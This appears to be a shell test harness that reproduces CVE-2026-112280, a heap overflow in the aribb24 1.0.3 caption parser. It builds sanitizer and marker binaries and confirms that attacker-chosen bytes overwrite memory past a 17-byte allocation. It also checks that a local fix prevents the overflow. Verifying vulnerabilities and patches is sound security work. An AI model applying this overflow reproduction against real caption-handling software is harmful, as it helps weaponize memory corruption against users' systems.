#!/bin/sh
# Replayable harness for CVE-2026-112280: aribb24 1.0.3 caption unit-size
# overflow through the public arib_parse_pes() parser. All inputs are local;
# no external system is contacted and no media player is started.
set -u
D=$(dirname "$0")
cd "$D" || exit 1
mkdir -p evidence
P=0
F=0
pass() { printf 'PASS %s\n' "$1"; P=$((P + 1)); }
fail() { printf 'FAIL %s\n' "$1"; F=$((F + 1)); }
has() { grep -q -- "$2" "$1"; }
sha() { sha256sum "$1" | cut -d' ' -f1; }

V=../src/pinned
PARSER=$V/parser.c
FIXED=$V/parser-fixed.c
PATCH=../src/local-fix.patch
SRC="$V/drcs.c $V/decoder.c $V/md5.c $V/aribb24.c"
INC="-I $V"
ASAN='ASAN_OPTIONS=detect_leaks=0'

# --- source pins -----------------------------------------------------------
[ "$(sha "$V/v1.0.3.tar.gz")" = f61560738926e57f9173510389634d8c06cabedfa857db4b28fb7704707ff128 ] && pass pin-tarball || fail pin-tarball
[ "$(sha "$PARSER")" = ff67fa62cfd6f08b2aa7ea1a273178abf32bf3fef4b1855ab550f23da9b06aa1 ] && pass pin-parser-v103 || fail pin-parser-v103
[ "$(sha "$FIXED")" = 2bd068c8370fb219824aaf6cc1f18e36a2203e69c5bc3d06aefbbb56bf7d1006 ] && pass pin-parser-fixed-local || fail pin-parser-fixed-local
[ "$(sha "$PATCH")" = 6950e8a58059d2dfc985f83aa339049cbd8e12efcf3b9b5b46c83a4cc2694412 ] && pass pin-local-fix-patch || fail pin-local-fix-patch
[ "$(sha "$V/drcs.c")" = 43dbd53fa96a575dd51d55c6bd9029cc31224a3da0785ed2cf89682379e1a705 ] && pass pin-drcs || fail pin-drcs
[ "$(sha "$V/decoder.c")" = 7072012a9c5f8a6e19306c433b642a57456a1ce5d830f944a33f5190beac0da7 ] && pass pin-decoder || fail pin-decoder
[ "$(sha "$V/aribb24.c")" = c86328d3b911524c059cdff3419c37a3427000b66ffd873d14d763ae613003ba ] && pass pin-aribb24 || fail pin-aribb24
[ "$(sha "$V/md5.c")" = bd0cb7ac96e21cfd1351e3506ff2374f7b5d9ca10e9971937b119530e7fc846b ] && pass pin-md5 || fail pin-md5
[ "$(sha "$V/aribb24/bits.h")" = 72448a490b7a38dc54c2fa036f8f21461931d52b7a7b271ba1d626131d5a120e ] && pass pin-bits-h || fail pin-bits-h
[ "$(sha "$V/aribb24/aribb24.h")" = 4d7cb9b964e876c06ec8095425637033b39aedcd83619feab85f8b65067f4bfd ] && pass pin-aribb24-h || fail pin-aribb24-h
[ "$(sha "$V/aribb24/parser.h")" = a9b2db7d0eddae453f0f79e5c0b963bd038fd90c55ca9e69e95dcad4137b280a ] && pass pin-parser-h || fail pin-parser-h
[ "$(sed -n '54,76p' "$PARSER" | sha256sum | cut -d' ' -f1)" = 79f76a6a32c13b1468d99a264d5b516c5ee7cc943e5e61b9bddee7d04d3a813d ] && pass verbatim-vuln-slice || fail verbatim-vuln-slice
[ "$(sed -n '363,386p' "$PARSER" | sha256sum | cut -d' ' -f1)" = f160a7de93cef02726cd349eff86fc50643d78d61f8abd3272e1b49ff5318381 ] && pass verbatim-alloc-slice || fail verbatim-alloc-slice

# --- builds ---------------------------------------------------------------
CFLAGS='-g -O0 -fno-omit-frame-pointer'
WRAP='-Wl,--wrap=calloc,--wrap=free'
gcc $CFLAGS $INC -o driver-plain driver.c $SRC -lm 2>evidence/build-plain.log && pass build-gcc-plain || fail build-gcc-plain
gcc $CFLAGS $INC -fsanitize=address -o driver-asan driver.c $SRC -lm 2>>evidence/build-asan.log && pass build-gcc-asan || fail build-gcc-asan
gcc $CFLAGS $INC -DFIXED -fsanitize=address -o driver-fixed driver.c $SRC -lm 2>>evidence/build-asan.log && pass build-gcc-fixed || fail build-gcc-fixed
clang $CFLAGS $INC -fsanitize=address -o driver-clang-asan driver.c $SRC -lm 2>evidence/build-clang.log && pass build-clang-asan || fail build-clang-asan
gcc -g3 -O0 $INC -DWRAP_ARENA $WRAP -o marker driver.c $SRC -lm 2>>evidence/build-plain.log && pass build-gcc-marker || fail build-gcc-marker
gcc -g3 -O0 $INC -DFIXED -DWRAP_ARENA $WRAP -o marker-fixed driver.c $SRC -lm 2>>evidence/build-plain.log && pass build-gcc-marker-fixed || fail build-gcc-marker-fixed

# --- chosen bytes beyond the caption allocation ---------------------------
./marker 64 16 0x41 >evidence/plain-attack-41.out 2>&1
has evidence/plain-attack-41.out 'RC=0 N=64 L=16 SUBSIZE=64' && has evidence/plain-attack-41.out 'ALLOC_REQ=17 FIRST_CHOSEN_OFF=17 CHOSEN_WORDS=47 FIRST=42 EXPECT=42 MATCH=YES' && has evidence/plain-attack-41.out 'OFFSET=17 OVERFLOW_START=17 GAP=0 CHOSEN_LEN=47' && pass plain-attack-chosen-41 || fail plain-attack-chosen-41
./marker 64 16 0x51 >evidence/plain-attack-51.out 2>&1
has evidence/plain-attack-51.out 'FIRST=52 EXPECT=52 MATCH=YES' && pass plain-attack-chosen-51 || fail plain-attack-chosen-51
./marker 8 16 0x41 >evidence/plain-safe.out 2>&1
has evidence/plain-safe.out 'RC=0 N=8 L=16 SUBSIZE=8' && has evidence/plain-safe.out 'FIRST_CHOSEN_OFF=-1 CHOSEN_WORDS=0 MATCH=NO' && pass plain-safe-no-overflow || fail plain-safe-no-overflow
./marker-fixed 64 16 0x41 >evidence/fixed-attack.out 2>&1
has evidence/fixed-attack.out 'RC=0 N=64 L=16 SUBSIZE=0' && has evidence/fixed-attack.out 'CHOSEN_WORDS=0 FIRST=00 EXPECT=42 MATCH=NO' && pass fixed-no-overflow || fail fixed-no-overflow

# --- ASan: true store in the real parser, two compilers -------------------
env $ASAN ./driver-asan 64 16 0x41 >evidence/asan-attack.out 2>&1
[ $? -ne 0 ] && has evidence/asan-attack.out 'heap-buffer-overflow' && has evidence/asan-attack.out 'WRITE of size 64' && has evidence/asan-attack.out 'parser.c:71' && has evidence/asan-attack.out '17-byte region' && pass asan-gcc-attack || fail asan-gcc-attack
env $ASAN ./driver-clang-asan 64 16 0x41 >evidence/asan-clang-attack.out 2>&1
[ $? -ne 0 ] && has evidence/asan-clang-attack.out 'heap-buffer-overflow' && has evidence/asan-clang-attack.out 'WRITE of size 64' && has evidence/asan-clang-attack.out 'parser.c:71' && pass asan-clang-attack || fail asan-clang-attack
env $ASAN ./driver-asan 8 16 0x41 >evidence/asan-safe.out 2>&1
[ $? -eq 0 ] && ! has evidence/asan-safe.out 'AddressSanitizer' && pass asan-safe-clean || fail asan-safe-clean
env $ASAN ./driver-fixed 64 16 0x41 >evidence/fixed-asan-attack.out 2>&1
[ $? -eq 0 ] && ! has evidence/fixed-asan-attack.out 'AddressSanitizer' && has evidence/fixed-asan-attack.out 'SUBSIZE=0' && pass fixed-asan-clean || fail fixed-asan-clean

# --- GDB: sink state after the verbatim memcpy ----------------------------
if command -v gdb >/dev/null 2>&1; then
    gdb -q -batch -x gdb-chosen.cmd ./marker >evidence/gdb-chosen.out 2>&1
    has evidence/gdb-chosen.out '$1 = 64' && has evidence/gdb-chosen.out '$2 = 64' && has evidence/gdb-chosen.out '$3 = 0x42' && has evidence/gdb-chosen.out '$4 = 0x43' && pass gdb-chosen-offset || fail gdb-chosen-offset
else
    fail gdb-chosen-offset
fi

printf 'RUN_ALL_OK %d PASS / %d FAIL\n' "$P" "$F"
[ "$F" -eq 0 ]
